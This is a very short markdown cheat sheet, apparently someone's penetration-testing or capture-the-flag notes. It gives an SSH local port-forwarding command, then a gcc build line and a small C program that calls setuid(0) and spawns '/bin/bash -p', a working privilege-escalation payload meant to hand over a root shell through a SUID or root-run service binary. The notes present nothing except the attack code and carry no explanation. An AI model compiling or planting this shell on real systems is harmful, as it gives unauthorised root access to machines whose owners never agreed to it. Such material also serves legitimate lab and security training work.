## SSH Tunnel
ssh -L 10000:localhost:10000 user@host_or_ip

## Simple c service.c
     gcc -o service /home/user/tools/suid/service.c
#### code
     int main() {`
             `setuid(0);`
             `system("/bin/bash -p");`
     `}`

